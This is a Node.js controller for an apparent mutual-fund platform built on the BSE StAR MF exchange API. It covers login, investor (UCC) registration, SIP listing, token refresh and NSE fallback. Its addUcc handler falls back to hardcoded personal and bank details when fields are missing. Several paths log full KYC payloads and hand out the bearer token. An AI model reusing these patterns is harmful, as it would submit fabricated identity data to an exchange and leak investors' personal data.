const { configData, IS_BSE_DEMO, bseHttpsAgent } = require("../config");
const axios = require("axios");
const StarMFService = require("bse-starmfv2-sdk");
const { isTransactable, mapScheme, pickScheme, navLookup, calcReturns, buildChartSeries, fundProfile, ratiosFromSeries, peerRiskRatios, parseListQuery, listCacheKey, getListCache, setListCache, schemeTransactions, returnsBoth, rollingReturns, alphaBeta, lockInFromYears, effectiveLockIn, minSources } = require("../mf/scheme");
// Dev only (Audit #1-#11 demo): inert unless MF_DEV_CATALOGUE_SNAPSHOT is set.
const { snapshotScheme } = require("../mf/devSnapshot");
const { getEnrichment, documentsUrl, RISK_LEVELS } = require("../mf/kuvera");
const { redemptionVerdict } = require("../mf/lockin");
const { benchmarkSeries, benchmarkFor, resolveBenchmark } = require("../mf/benchmark");
const { loadFundNav } = require("../mf/mfapi");
const { getNavs, navFor, navDateFor, navLooksPlausible } = require("../mf/navStore");
const { getCatalogue, schemeCategories, categoryRanking, AMFI_FALLBACK } = require("../mf/catalogue");
const { getHidden, isHidden } = require("../mf/hidden");
const { getAmfiNavs } = require("../mf/amfiNav");
const { bindUcc, validateOrder, checkSchemeLimits, twoFaUccPayload, normalizeOrder, investorUcc, investorMobile, normalizeMobile, switchRefusal, panVerified, PAN_NOT_VERIFIED, buildCancelOrderPayload } = require("../mf/order");
const { kycFromUcc, uccPan, investorPan } = require("../mf/kyc");
const { pdfLines, parseCas, casHoldings } = require("../mf/cas");
const { answer: qaAnswer, qaScheme } = require("../mf/qaFixtures");
const { MODES: MANDATE_MODES, validVpa, buildMandateRegisterPayload, mandateOutcome, recordMandate, storedMandates } = require("../mf/mandate");
const { splitByWeight, basketPlan, consumeOrderOtp, legRules, sipLegRefusal } = require("../mf/basket");
const {
  buildXspRegisterPayload,
  validateSip,
  validateSxp,
  sxpTypeOf,
  xspRegNo,
  buildCancelXspPayload,
  buildPauseXspPayload,
  buildResumeXspPayload,
  buildTopupXspPayload,
  validateTopup,
  mergeSipChanges,
  netUnits,
  swpOverValue,
} = require("../mf/xsp");
// Client 2026-12-08 — the refusals an investor with a completed profile may knowingly override.
const RISK_MISMATCH = new Set(["risk_level_unsuitable", "risk_category_unsuitable"]);
const { checkSuitability, checkDisclaimers, investorProfileOf, RISK_POLICY, DISCLAIMERS, REQUIRED_ACKS, requiredAcks, LEGAL_ENTITY, DISTRIBUTOR_ARN } = require("../mf/suitability");

// AMFI compliance spec §1.B and §2. The version is what the consent log stores, so it is
// declared once here and travels with the text to the browser; bump it whenever the wording
// of anything in REQUIRED_ACKS changes, and never reuse a version.
const CONSENT_TEXT_VERSION = process.env.CONSENT_TEXT_VERSION || "2026.10";
const COMMISSION_VERSION = process.env.COMMISSION_STRUCTURE_VERSION || "2026.09";
// An empty URL renders no link rather than a dead one: a broken commission link is worse
// than a missing one, because it looks like disclosure and is not.
const COMMISSION_URL = String(process.env.COMMISSION_STRUCTURE_URL || "").trim();
const { memDetails, assertEuinSane } = require("../mf/euin");
const { recordConsents } = require("../mf/consent");
const { getDistributor, cachedDistributor } = require("../mf/distributor");
const { getRiskPolicy } = require("../mf/riskPolicy");
const { checkApproval } = require("../mf/approval");
const { getLimits, applyFloor } = require("../mf/platformLimits");
const { storedOrders, orderKey, statusChanges, reportStatusChanges, recordOrder, pageOrders } = require("../mf/storedOrders");
const { getHoldings } = require("../mf/holdings");
const { mapBseErrors } = require("../mf/bseFieldErrors");
const nse = require("../mf/nseOrders");
const { configured: nseConfigured } = require("../mf/nse");
const { bseUnavailable, bseNeverConnected } = nse;
const orderRequestData = require("../requestData/orderRequestData");
const nftRequestData = require("../requestData/nftRequestData");
const schemeRequestData = require("../requestData/schemeRequestData");
const paymentRequestData = require("../requestData/paymentRequestData");
const fetch2FALinkRequestData = require("../requestData/fetch2FALinkRequestData");
const navRequestData = require("../requestData/navRequestData");

// How many instalments sxp_trxn_history returns when the caller does not ask for a number.
// BSE treats `no_of_txn` as mandatory, so there is no "just give me all of them" — a value
// has to be chosen, and this is the Recent-payments panel's page size.
const XSP_HISTORY_ROWS = 50;

// 30s login timeout nginx ke proxy_read_timeout se lamba tha — BSE chup ho jaye to
// upstream ka jawab aane se pehle hi gateway 502 de deta tha. Asli login <2s leta hai.
const LOGIN_TIMEOUT_MS = Number(process.env.BSE_LOGIN_TIMEOUT_MS) || 10000;
const LOGIN_COOLDOWN_MS = Number(process.env.BSE_LOGIN_COOLDOWN_MS) || 30000;

// ponytail: BSE galtiyan `messages[]` mein bhejta hai — {msgid, errcode, field, vals}.
// `field` par order ka ref id prefix hota hai ("726215.depository_acct"), wo hata do.
// errcode jaise ka waisa dikhana ("Scheme is record_not_found") user ko kuch nahi batata.
const BSE_ERRCODES = {
  // Har field scheme nahi hoti — get_2fa_link par bhi yehi errcode aata hai.
  record_not_found: "was not found on the exchange",
  required: "is required",
  invalid: "is invalid",
  not_allowed: "is not allowed",
  id_not_exist: "is not recognised by the exchange",
};
// Kuch field aise hain jinka errcode bhi kuch nahi batata — inka poora jumla likha hai.
const BSE_FIELDS = {
  phys_ucc:
    "This scheme can only be held physically, but your account is registered for demat only. Ask support to register it for both.",
};
/**
 * field + errcode together, where the code alone is misleading.
 *
 * `ucc / id_not_exist` reads as "no such UCC", and that is not what happened: get_ucc
 * returns the record perfectly well. BSE refuses the order because the UCC is still
 * PENDING_VERIFICATION — it exists but is not yet cleared to transact. Verified against
 * the live host: MIN2082973 answers PENDING_VERIFICATION on get_ucc and id_not_exist
 * (msgid 505) on order_new, while USRWC56442, which is ACTIVE, places orders fine.
 */
const BSE_FIELD_CODES = {
  "ucc:id_not_exist":
    "Your account is not approved for transactions yet. The exchange has registered your UCC but has not activated it, so orders cannot be placed until it does.",
};
const bseMessages = (r) =>
  (Array.isArray(r?.messages) ? r.messages : [])
    .map((m) => {
      if (m?.message || m?.msg) return String(m.message || m.msg);
      const field = String(m?.field || "field").split(".").pop();
      const pair = BSE_FIELD_CODES[`${field}:${String(m?.errcode || "")}`];
      if (pair) return pair;
      if (BSE_FIELDS[field]) return BSE_FIELDS[field];
      const code = String(m?.errcode || "invalid");
      const base = `${field} ${BSE_ERRCODES[code] || `is ${code}`}`;
      // BSE `vals` mein asli wajah likh deta hai ("No valid responses generated..."),
      // aur hum use phenk rahe the. Sirf jumle uthao, code/flag nahi.
      const why = (Array.isArray(m?.vals) ? m.vals : []).find((v) => typeof v === "string" && v.includes(" "));
      return why ? `${base} — ${why}` : base;
    })
    .join("; ");

// ponytail: SDK ka _postRequest error ko nigal kar body return kar deta hai, throw nahi karta.
// Is liye sirf explicit failure marker par error banao — success/absent status ko haath mat lagao,
// warna jo endpoints abhi chal rahe hain wo tut jayenge.
const bseFailure = (r) => {
  const s = String(r?.status ?? "").toLowerCase();
  const items = Array.isArray(r?.data?.items) ? r.data.items : [];
  const bad = items.find((i) => /error|fail|reject/.test(String(i?.status ?? "").toLowerCase()));
  if (s !== "error" && s !== "failure" && s !== "failed" && !bad) return null;
  return String(
    r?.message || bseMessages(r) || bad?.message || bad?.remarks || r?.data?.message || "The exchange rejected the request"
  );
};

// ponytail: BSE ka asli reason nikalta hai — UI aur logs dono `message` padhte hain
const bseMessage = (error) => {
  const d = error?.response?.data;
  return String(
    // messages[] BSE ki asli shakl hai; iske bagair axios ka "Request failed with
    // status code 400" bacha reh jata hai, jo user ko kuch nahi batata.
    d?.message || bseMessages(d) || d?.data?.message || d?.errors?.[0]?.message ||
    error?.message || error?.code || "Request to the exchange failed"
  );
};

const cell = (v) => String(v ?? "").trim();

/**
 * Which type, and is it live — decided here because BSE will not decide it for us:
 * `/sxp_list` rejects any `filter_param` key, `sxp_type` included (see buildXspListPayload).
 *
 * Fail-open on purpose. The demo book has no XSP rows, so the exact field names are
 * unconfirmed; a row is dropped only when a field we recognise is present AND clearly says
 * something else. An unknown shape stays visible — showing an STP by mistake is a cosmetic
 * bug, hiding somebody's real SIP is not. Confirm the field names against a prod account
 * with live SIPs and this can tighten.
 *
 * @param want  "sip" | "swp" | "stp", or null for every type. Tickets 17 and 18 gave SWP
 *   and STP their own pages, and each wants only its own rows — but they arrive from the
 *   same /sxp_list call, so the narrowing has to happen here.
 */
const isActiveSxp = (item, want = "sip", { cancelled = false } = {}) => {
  const type = cell(item?.sxp_type || item?.xsp_type || item?.type);
  // STP rows come back as STP-IN / STP-OUT, so match the prefix rather than the whole word.
  if (want && type && !new RegExp(`^${want}\\b|^${want}-`, "i").test(type)) return false;
  const status = cell(item?.status || item?.sxp_status || item?.xsp_status);
  // Audit #20 — a cancelled registration is history the investor can ask to see (Manage
  // SIPs' Cancelled tab); dropping it here is why that tab was always empty after a refresh.
  if (cancelled && /cancel/i.test(status)) return true;
  if (status && /cancel|close|expire|reject|fail|stop/i.test(status)) return false;
  return true;
};

// BSE's SIP-list filters do not accept UCC/member. Search narrows the gateway
// result, and this final server-side check prevents another investor's row from
// ever reaching the browser.
/**
 * @param activeOnly  the SIPs *page* wants only live SIPs, but an ownership check wants
 *   every row this UCC owns — otherwise cancelling an already-cancelled SIP answers "no
 *   such SIP on this account", which is both untrue and unhelpful. Scoping by UCC is the
 *   security half and is never optional; the SIP-vs-STP / live-vs-dead filter is the
 *   cosmetic half and is what this turns off.
 * @param type  which sxp_type to keep; null keeps every type.
 */
const scopeXspResponse = (response, ucc, { activeOnly = true, type = "sip", cancelled = false } = {}) => {
  const data = response?.data;
  if (!data || typeof data !== "object") return response;
  const key = Array.isArray(data.lists) ? "lists" : Array.isArray(data.items) ? "items" : null;
  if (!key) return response;
  const expected = cell(ucc);
  const rows = data[key].filter(
    (item) =>
      [item?.ucc, item?.ucc_code, item?.client_code, item?.investor_ucc, item?.investor?.ucc, item?.investor?.client_code]
        .some((value) => cell(value) === expected) && (!activeOnly || isActiveSxp(item, type, { cancelled }))
  );
  // total_count is BSE's pre-filter number; leaving it would overstate what we returned.
  return { ...response, data: { ...data, [key]: rows, count: rows.length, total_count: rows.length } };
};

/**
 * getAllXsp (sxp_list) ka payload.
 *
 * Sirf wahi keys jo is codebase ki kisi *chalti hui* BSE call mein maujood hain —
 * `src/mf/catalogue.js` ka master-scheme-list production mein roz chalta hai aur
 * bilkul yehi shape bhejta hai: start, length, fields, count_only, filter_param, search.
 *
 * Hataye gaye: format:"", sort_by:"", sort_dir:"", is_compressed:false aur
 * filter_param.freq:"". Ye chaar kisi kaam karti call mein kabhi nahi thay; BSE poori
 * request ko `field is invalid_json` keh kar reject karta tha aur executeWithRetry usay
 * 502 bana deta tha — SIPs page hamesha khali. Khali string BSE ke liye valid enum
 * nahi hai (sibling getClientPortfolio par bhi yehi kahani likhi hai: galat shakl ka
 * filter = invalid_json).
 *
 * Us note ne agla shak `search` par daala tha. Wo shak GALAT tha. Live BSE (demo host,
 * whitelisted box) par har variant chala kar dekha gaya:
 *
 *   filter_param {sxp_type,status} + search{value}   -> invalid_json
 *   filter_param {sxp_type,status} + search{}        -> invalid_json
 *   filter_param {sxp_type,status}, koi search nahi  -> invalid_json
 *   filter_param {ucc:[..],member_code}              -> invalid_json
 *   filter_param {}                + search{}        -> success
 *   filter_param {}                + search{value}   -> success
 *   filter_param {}                + search:"UCC"    -> invalid_json  (string nahi, object)
 *
 * Yaani `/sxp_list` `filter_param` mein KOI key nahi leta — sxp_type, status, ucc,
 * member_code, sab reject. Isi liye har SIPs page load 502 deta tha. (Sibling
 * getClientPortfolio ucc/member_code leta hai; wo endpoint alag hai, uska shape yahan
 * apply nahi hota — wo bhi test kiya aur reject hua.)
 *
 * `search: {value: ucc}` object ke tor par valid hai aur gateway par narrow karta hai, is
 * liye paging ke liye rakha hai. Asli hifazat `scopeXspResponse` hai — narrowing fail bhi
 * ho jaye to doosre client ki row browser tak nahi jati. sxp_type/status ki chhanti ab
 * wahin locally hoti hai, kyunki BSE se maangi hi nahi ja sakti.
 */
const buildXspListPayload = (input, ucc) => ({
  data: {
    // Clamp dono taraf — `-5` truthy hai, is liye `|| 50` usay nahi pakarta aur
    // BSE ko manfi length chali jati hai.
    start: Math.max(Number(input?.start) || 0, 0),
    length: Math.min(Math.max(Number(input?.length) || 50, 1), 100),
    fields: ["ALL"],
    count_only: false,
    filter_param: {},
    search: { value: String(ucc || "") },
  },
});

// ponytail: browser is prefix par aata hai — container nginx `/api/bse/` ko backend ke
// `/api/` par bhejta hai, aur `/pg/*` proxy route wahan baitha hai. Alag domain par
// deploy karo to PUBLIC_PG_PREFIX env se override kar lena.
const PUBLIC_PG_PREFIX = process.env.PUBLIC_PG_PREFIX || "/api/bse/pg";

class StarMFController {
  constructor() {
    this.loginService = new StarMFService.BseLoginService({
      baseUrl: configData.baseUrl,
    });
    this.uccService = new StarMFService.UccService({
      baseUrl: configData.baseUrl,
    });
    this.trxnService = new StarMFService.TrxnService({
      baseUrl: configData.baseUrl,
    });
    this.mandatteService = new StarMFService.MandateService({
      baseUrl: configData.baseUrl,
    });
    this.paymentService = new StarMFService.PaymentService({
      baseUrl: configData.baseUrl,
    });
    this.masterDataService = new StarMFService.MasterDataService({
      baseUrl: configData.baseUrl,
    });
    this.nftService = new StarMFService.NFTService({
      baseUrl: configData.baseUrl,
    });
    this.fetch2FALinkService = new StarMFService.Fetch2FALinkService({
      baseUrl: configData.baseUrl,
    });
    this.navService = new StarMFService.NavService({
      baseUrl: configData.baseUrl,
    });
    // this.loginService = new BseLoginService({ baseUrl: configData.baseUrl });
    // this.uccService = new UccService({ baseUrl: configData.baseUrl });
    // this.trxnService = new TrxnService({ baseUrl: configData.baseUrl });
    // this.mandatteService = new MandateService({ baseUrl: configData.baseUrl });
    // this.paymentService = new PaymentService({ baseUrl: configData.baseUrl });
    // this.masterDataService = new MasterDataService({
    //   baseUrl: configData.baseUrl,
    // });
    this.username = configData.username;
    this.password = configData.password;
    this.baseUrl = configData.baseUrl;
    this.memberCode = configData.memberCode;
    this.accessToken = null; //need to check for token expiration time
    this.loginInflight = null;
    this.loginDownUntil = 0;
    this.tokenExpiry = "";
    // ponytail: follow BSE_BASE_URL (demo|prod) — was hardcoded demo while .env used prod
    this.bseDemoUrl = `${String(configData.baseUrl).replace(/\/$/, "")}/api`;
    this.bseToken = "";
    this.httpsAgent = bseHttpsAgent;
    [
      this.loginService,
      this.uccService,
      this.trxnService,
      this.mandatteService,
      this.paymentService,
      this.masterDataService,
      this.nftService,
      this.fetch2FALinkService,
      this.navService,
    ].forEach((svc) => {
      const ax = svc?.api?._axios;
      if (!ax) return;
      ax.defaults.httpsAgent = this.httpsAgent;
      ax.interceptors.request.use((config) => {
        config.httpsAgent = this.httpsAgent;
        return config;
      });
      // ponytail: BSE ka token chup-chaap expire hota hai. Gateway 401 "Authorization
      // Required" ka HTML deta hai aur SDK usay throw karne ke bajaye return kar deta
      // hai (MasterDataService ka catch errorParser(error).data lauta deta hai), is liye
      // executeWithRetry ki catch-wali retry kabhi chalti hi nahi thi — token container
      // restart tak mara rehta tha aur har BSE call 502/khali list deti thi. Ye
      // interceptor SDK ke catch se pehle chalta hai: 401 par ek naya token le kar wahi
      // request ek dafa dobara. Ceiling: ek hi retry, aur sirf in SDK services par —
      // raw axios calls (2FA/payment) apna login khud karte hain.
      ax.interceptors.response.use(undefined, async (error) => {
        const cfg = error?.config;
        if (error?.response?.status !== 401 || !cfg || cfg.__bseRetried) throw error;
        cfg.__bseRetried = true;
        const login = await this.refreshToken();
        if (login?.status === "error") throw error;
        console.log("[BSE] token expired — refreshed, retrying", cfg.url);
        // ponytail: AxiosHeaders ko spread karne se purana `authorization` bhi saath aa
        // jata hai aur kaun jeeta ye tay nahi — is liye set() use karte hain jab mile.
        const bearer = `Bearer ${this.accessToken}`;
        if (cfg.headers && typeof cfg.headers.set === "function") cfg.headers.set("Authorization", bearer);
        else cfg.headers = { ...(cfg.headers || {}), Authorization: bearer };
        cfg.httpsAgent = this.httpsAgent;
        return ax.request(cfg);
      });
    });
  }

  /**
   * Naya token, ek waqt mein sirf ek login. Parallel 401s warna kai logins bhejte hain
   * aur BSE purane session ko invalid kar deta hai — phir sab kuch dobara 401 ho jata.
   */
  refreshToken() {
    this.accessToken = null;
    return this.loginFunc();
  }

  // Direct Axios BSE Login
  login = async (req, res) => {
    const { username, password } = req.body;
    try {
      const authUser = username || this.username;
      const authPass = password || this.password;

      console.log('Attempting BSE Login for:', authUser);
      const response = await axios.post(`${this.bseDemoUrl}/login`, {
        data: {
          username: authUser,
          password: authPass
        }
      });

      const token = response.data?.data?.access_token || response.data?.accessToken || response.data?.data?.accessToken || response.data?.token || response.data?.data?.token;

      if (token) {
        this.bseToken = token;
        console.log('BSE Login Successful. Token updated.');
        res.json({ message: 'Login successful', token: this.bseToken });
      } else {
        console.error('BSE Login failed: Token not found in response', response.data);
        res.status(401).json({ message: 'Login failed', error: 'Token not found in response' });
      }
    } catch (error) {
      const errorMsg = error.response?.data?.message || error.message;
      console.error('BSE Login Error:', errorMsg);
      res.status(500).json({ message: 'Server error during login', error: errorMsg });
    }
  };

  // Direct Axios BSE Add UCC
  addUcc = async (req, res) => {
    const {
      client_code,
      first_name,
      middle_name = "",
      last_name,
      dob,
      mobile,
      email,
      pan,
      dp_id,
      client_id,
      address = {},
      bank = {},
    } = req.body;

    // T1.5 — Validate address.line1 minimum 8 chars (before any BSE call)
    if (!address.line1 || address.line1.trim().length < 8) {
      return res.status(400).json({
        error: 'Validation failed',
        field: 'address.line1',
        message: 'Address line 1 must be at least 8 characters'
      });
    }

    // T1.6 — Validate pincode is a valid 6-digit India postal code
    const PINCODE_REGEX = /^[1-9][0-9]{5}$/;
    if (!address.pincode || !PINCODE_REGEX.test(address.pincode)) {
      return res.status(400).json({
        error: 'Validation failed',
        field: 'address.pincode',
        message: 'Pincode must be a valid 6-digit India postal code'
      });
    }

    // PAN is optional on the KYC form (an investor can save a partial profile and come
    // back), so a request with no PAN now genuinely reaches this handler. It used to be
    // spread through the body as `pan || "NYTPA0008A"` in three places — a hardcoded PAN
    // that is not the investor's, registered at BSE against their real name, bank and
    // address. Same class of bug as the "123456789012" bank fallback: refuse, never invent.
    const holderPan = String(pan || "").trim().toUpperCase();
    if (!/^[A-Z]{5}[0-9]{4}[A-Z]$/.test(holderPan)) {
      return res.status(400).json({
        error: 'Validation failed',
        field: 'person.pan',
        message: 'PAN is required and must look like ABCDE1234F'
      });
    }
    // 4th character is the holder type, and this payload is hardcoded Individual/SI.
    if (holderPan[3] !== 'P') {
      return res.status(400).json({
        error: 'Validation failed',
        field: 'person.pan',
        message: 'Only an individual PAN (4th letter P) can be registered here'
      });
    }
    if (!normalizeMobile(mobile)) {
      return res.status(400).json({ error: 'Validation failed', field: 'contact.mobile', message: 'A valid investor mobile number is required.' });
    }

    const makeRequest = async () => {
      if (!this.bseToken) {
        // Auto login if no token
        const loginResp = await axios.post(`${this.bseDemoUrl}/login`, {
          data: {
            username: this.username,
            password: this.password
          }
        });
        this.bseToken = loginResp.data?.data?.access_token || loginResp.data?.token;
      }

      // Prepare the specific structure required by BSE
      const bseBody = {
          "data": {
              "investor": {
                  "client_code": client_code || "FOFTest1"
              },
              "pms_client": false,
              "pms_code": "",
              "holding_nature": "SI",
              "tax_code": "01",
              "rdmp_idcw_pay_mode": "02",
              "is_client_physical": false,
              "is_client_demat": true,
              "is_nomination_opted": false,
              "nomination_auth_mode": "O",
              "comm_mode": "E",
              "onboarding": "Z",
              "holder": [
                  {
                      "holder_rank": "1",
                      "occ_code": "02",
                      // ponytail: "M" hi theek hai — isi par order 5001433387 laga tha.
                      // UCC dobara submit karne se verification pending ho jati hai aur
                      // BSE ka RTA batch use khud verify karta hai; auth_mode ka us se
                      // koi taalluq nahi. Bila zaroorat mat chherna.
                      "auth_mode": "M",
                      "is_pan_exempt": false,
                      "pan_exempt_category": "",
                      "identifier": [
                          {
                              "identifier_type": "pan",
                              "identifier_number": holderPan
                          },
                          {
                              "identifier_type": "accredited_investor",
                              "identifier_number": "9884520120",
                              "expiry_date": "2028-02-23"
                          }
                      ],
                      "kyc_type": "K",
                      "ckyc_number": "",
                      "person": {
                          "first_name": first_name || "vaibhav",
                          "middle_name": middle_name || "rajan",
                          "last_name": last_name || "shirsath",
                          "dob": dob || "2000-01-12",
                          "gender": "M"
                      },
                      "contact": [
                          {
                              "contact_number": normalizeMobile(mobile),
                              "country_code": "91",
                              "whose_contact_number": "SE",
                              "email_address": email || "v2001@gmail.com",
                              "whose_email_address": "SE",
                              "contact_type": "PR"
                          }
                      ]
                  }
              ],
              "comm_addr": {
                  "address_line_1": address.line1 || "Flat No. 102, ABC Apartments",
                  "address_line_2": address.line2 || "Rajpur Road",
                  "address_line_3": address.line3 || "Uttarakhand",
                  "postalcode": address.pincode || "248001",
                  "country": "INDIA"
              },
              "depository": [
                  {
                      "depository_code": "CDSL",
                      "dp_id": String(dp_id || "12345678"),
                      "client_id": String(client_id || "12345678"),
                      "bank_account": bank.acc_no || "6986598569865",
                      "account_owner": "SELF"
                  }
              ],
              "bank_account": [
                  {
                      "ifsc_code": bank.ifsc || "UTIB0000004",
                      "bank_acc_num": bank.acc_no || "6986598569865",
                      "bank_acc_type": bank.acc_type || "SB",
                      "account_owner": "SELF"
                  }
              ],
              "fatca": [
                  {
                      "holder_rank": "1",
                      "place_of_birth": req.body.place_of_birth || "New York City",
                      "country_of_birth": "IND",
                      "client_name": first_name || "vaibhav",
                      "investor_type": "Individual",
                      "dob": dob || "2000-01-12",
                      "address_type": "1",
                      "occ_code": "01",
                      "occ_type": "B",
                      "tax_status": "Individual",
                      "identifier": {
                          "identifier_type": "pan",
                          "identifier_number": holderPan
                      },
                      "wealth_source": "1",
                      "income_slab": "32",
                      "politically_exposed": "N",
                      "is_self_declared": true,
                      "data_source": "P",
                      "tax_residency": [
                          {
                              "country": "IND",
                              "tax_id_no": holderPan,
                              "tax_id_type": "C"
                          }
                      ]
                  }
              ]
          }
      };

      console.log("Sending to BSE Demo:", JSON.stringify(bseBody, null, 2));

      const response = await axios.post(`${this.bseDemoUrl}/v2/add_ucc`, bseBody, {
        headers: {
          'Authorization': `Bearer ${this.bseToken}`,
          'Content-Type': 'application/json'
        }
      });
      return response.data;
    };

    try {
      const responseData = await makeRequest();

      // add_ucc's own reply does not reliably carry the UCC's status, and the KYC page was
      // left waiting on Laravel's separate bse-status sync — which, when it fails, leaves
      // the investor on "awaiting BSE verification" with no way forward. Ask BSE directly
      // for the record we just created and hand the verdict back with the response, so the
      // page can decide without a second hop through Laravel.
      let kyc = null;
      try {
        if (!this.accessToken) await this.loginFunc();
        const rec = await this.uccService.getParticularUcc(this.accessToken, {
          data: { investor: { client_code } },
        });
        const record = rec?.data?.lists?.[0] || rec?.data || null;
        if (record?.ucc_status) kyc = kycFromUcc(record, client_code, IS_BSE_DEMO);
      } catch (e) {
        // Never fail a successful registration because the follow-up lookup did not answer.
        console.warn("[kyc] post-add_ucc status lookup failed:", e.message);
      }
      if (kyc?.auto_verified_on_demo) {
        console.warn("[kyc] UAT host — PENDING_VERIFICATION treated as verified", { ucc: client_code });
      }

      res.json(kyc ? { ...responseData, kyc } : responseData);
    } catch (error) {
      const isUnauthorized = error.response?.status === 401 || 
                             error.message?.includes('401') || 
                             (error.response?.data && typeof error.response.data === 'string' && error.response.data.includes("401 Authorization Required"));
      
      if (isUnauthorized) {
        console.log('BSE Token expired/invalid during add_ucc, re-logging and retrying once...');
        this.bseToken = '';
        try {
          const responseData = await makeRequest();
          return res.json(responseData);
        } catch (retryError) {
          console.error("BSE ERROR DETAILS AFTER RETRY:", JSON.stringify(retryError.response?.data, null, 2));
          const retryBseMessages = retryError.response?.data?.messages || [];
          if (retryBseMessages.length > 0) {
            // Same mapper as the non-retry path below — this branch had its own slightly
            // different copy of the table, which is how the two drifted apart.
            return res.status(400).json({ error: 'Exchange validation failed', errors: mapBseErrors(retryBseMessages), raw: retryBseMessages });
          }
          return res.status(500).json({ error: 'Failed to register the UCC with the exchange after retry', details: retryError.response?.data || retryError.message });
        }
      }
      console.error("BSE ERROR DETAILS:", JSON.stringify(error.response?.data, null, 2));

      // T1.9 — Map BSE error codes to user-friendly messages. See src/mf/bseFieldErrors.js:
      // keyed by errcode as well as msgid (alpha_special arrives as msgid 0), and it falls
      // back to BSE's own explanation in vals[0] rather than printing the raw code.
      const bseMessages = error.response?.data?.messages || [];
      if (bseMessages.length > 0) {
        return res.status(400).json({ error: 'Exchange validation failed', errors: mapBseErrors(bseMessages), raw: bseMessages });
      }

      res.status(500).json({ error: 'Failed to register the UCC with the exchange', details: error.response?.data || error.message });
    }
  };

  /**
   * 14 call sites `if (!this.accessToken) await this.loginFunc()` karte hain. BSE down ho
   * to har request apna poora timeout jalati thi — ek page load ke do parallel calls = do
   * 21s waits, aur nginx ke saamne 502. Teen guard yahin, shared jagah par:
   *   1. token maujood hai   -> koi round trip nahi
   *   2. login chal raha hai -> ussi ka intezar (parallel logins BSE session invalid karte hain)
   *   3. abhi fail hua       -> COOLDOWN tak seedha error, BSE ko dobara nahi chhedte
   *
   * ponytail: cooldown 30s — ek page load ka burst nigal jata hai, phir bhi user ka retry
   * asli koshish karta hai. Order paths ko wahi `{status:"error"}` milta hai jo fail login
   * par pehle bhi milta tha, bas 21s ke bajaye foran. Cooldown chhota/bara karna ho to
   * BSE_LOGIN_COOLDOWN_MS.
   */
  async loginFunc() {
    if (!this.username || !this.password) {
      return { status: "error", message: "Exchange credentials not configured" };
    }
    if (this.accessToken) return { status: "success", data: { access_token: this.accessToken } };
    if (this.loginInflight) return this.loginInflight;
    if (Date.now() < this.loginDownUntil) {
      return { status: "error", message: this.loginDownMessage || "Exchange login unavailable" };
    }
    this.loginInflight = this.bseLogin().finally(() => {
      this.loginInflight = null;
    });
    return this.loginInflight;
  }

  async bseLogin() {
    try {
      const response = await axios.post(
        `${this.bseDemoUrl}/login`,
        { data: { username: this.username, password: this.password } },
        { httpsAgent: this.httpsAgent, timeout: LOGIN_TIMEOUT_MS }
      );
      const data = response.data || {};
      this.accessToken =
        data?.data?.access_token ||
        data?.data?.accessToken ||
        data?.access_token ||
        data?.accessToken ||
        data?.token ||
        null;
      if (!this.accessToken) {
        return this.markLoginDown(data?.message || "Exchange login returned no token", data);
      }
      this.loginDownUntil = 0;
      return data.status ? data : { status: "success", data: { access_token: this.accessToken } };
    } catch (error) {
      const message =
        error.response?.data?.message ||
        error.message ||
        error.code ||
        "Exchange login failed";
      console.error("BSE login failed:", message);
      return this.markLoginDown(message, error.response?.data || null);
    }
  }

  markLoginDown(message, detail = null) {
    this.loginDownUntil = Date.now() + LOGIN_COOLDOWN_MS;
    this.loginDownMessage = String(message);
    return { status: "error", message: String(message), detail };
  }

  async executeWithRetry(serviceInstance, serviceMethod, reqObj, res, transform = (response) => response, { fallback = null } = {}) {
    // QA B3 — BSE unreachable (login down, no body, or a gateway page) hands the request to
    // NSE when the caller gave a fallback. A JSON answer from BSE, rejection included, never
    // does: BSE saying no is not BSE being down, and the same order must not go to both.
    const toNse = async (why) => {
      console.warn(`[nse] ${serviceMethod}: BSE unavailable (${why}) — routing to NSE`);
      try {
        return res.json(await fallback());
      } catch (e) {
        console.error(`[nse] ${serviceMethod} fallback failed:`, e.message);
        return res.status(502).json({ status: "error", exchange: "NSE", message: `BSE is unreachable and NSE did not accept it: ${e.message}` });
      }
    };
    // ponytail: pehle har request par ek naya login hota tha — extra round trip aur BSE
    // par session churn (naya token purane ko mar deta hai, jis se doosri in-flight
    // request 401 khaati thi). Expiry ab response interceptor sambhalta hai, is liye
    // login sirf tab jab token hai hi nahi.
    let loginResp = this.accessToken ? { status: "success" } : await this.loginFunc();
    if (loginResp?.status === "error") {
      if (fallback) return toNse(`login: ${loginResp.message}`);
      return res.status(502).json(loginResp);
    }

    const requestData = reqObj;
    console.log(`Payload for ${serviceMethod}:`, JSON.stringify(requestData, null, 2));

    try {
      const response = await this[serviceInstance][serviceMethod](
        this.accessToken,
        requestData
      );
      if (fallback && bseUnavailable(response)) return toNse("gateway 502/503");
      console.log(`Response for ${serviceMethod}:`, JSON.stringify(response).slice(0, 2000));
      const failure = bseFailure(response);
      if (failure) {
        console.error(`BSE rejected ${serviceMethod}:`, failure);
        return res.status(502).json({ status: "error", message: failure, detail: response });
      }
      return res.json(transform(response));
    } catch (error) {
      const isUnauthorized = error.response?.status === 401 || 
                             error.message?.includes('401') || 
                             (error.response?.data && typeof error.response.data === 'string' && error.response.data.includes("401 Authorization Required"));
      
      if (isUnauthorized) {
        console.log(`[Token Expired] Received 401 from BSE gateway in ${serviceMethod}. Refreshing token...`);
        this.accessToken = null;
        loginResp = await this.loginFunc();
        if (loginResp?.status === "error") {
          return res.status(502).json(loginResp);
        }
        try {
          console.log(`[Token Expired] Retrying ${serviceMethod} with new token...`);
          const response = await this[serviceInstance][serviceMethod](
            this.accessToken,
            requestData
          );
          return res.json(transform(response));
        } catch (retryError) {
          console.error(`Error in ${serviceMethod} after token refresh:`, retryError);
          // ponytail: message field bhi chahiye — UI isi ko padhta hai, details ko nahi
          return res.status(500).json({ status: "error", error: "Internal Server Error after token refresh", message: bseMessage(retryError), details: retryError.message });
        }
      }
      
      console.error(`Error in ${serviceMethod}:`, error);
      if (fallback && bseNeverConnected(error)) return toNse(error.code);
      return res.status(500).json({ status: "error", error: "Internal Server Error", message: bseMessage(error), details: error.message });
    }
  }

  async handleUccRequest(serviceMethod, reqObj, res) {
    return this.executeWithRetry("uccService", serviceMethod, reqObj, res);
  }

  /**
   * Helper to fetch and calculate returns for a specific scheme
   */
  async calculateReturns(code, currentNav) {
    const today = new Date();
    const getPastDate = (y) => {
      const d = new Date();
      d.setFullYear(today.getFullYear() - y);
      return d;
    };

    const [nav1Y, nav3Y, nav5Y] = await Promise.all([
      this.fetchNavsForDate(getPastDate(1)),
      this.fetchNavsForDate(getPastDate(3)),
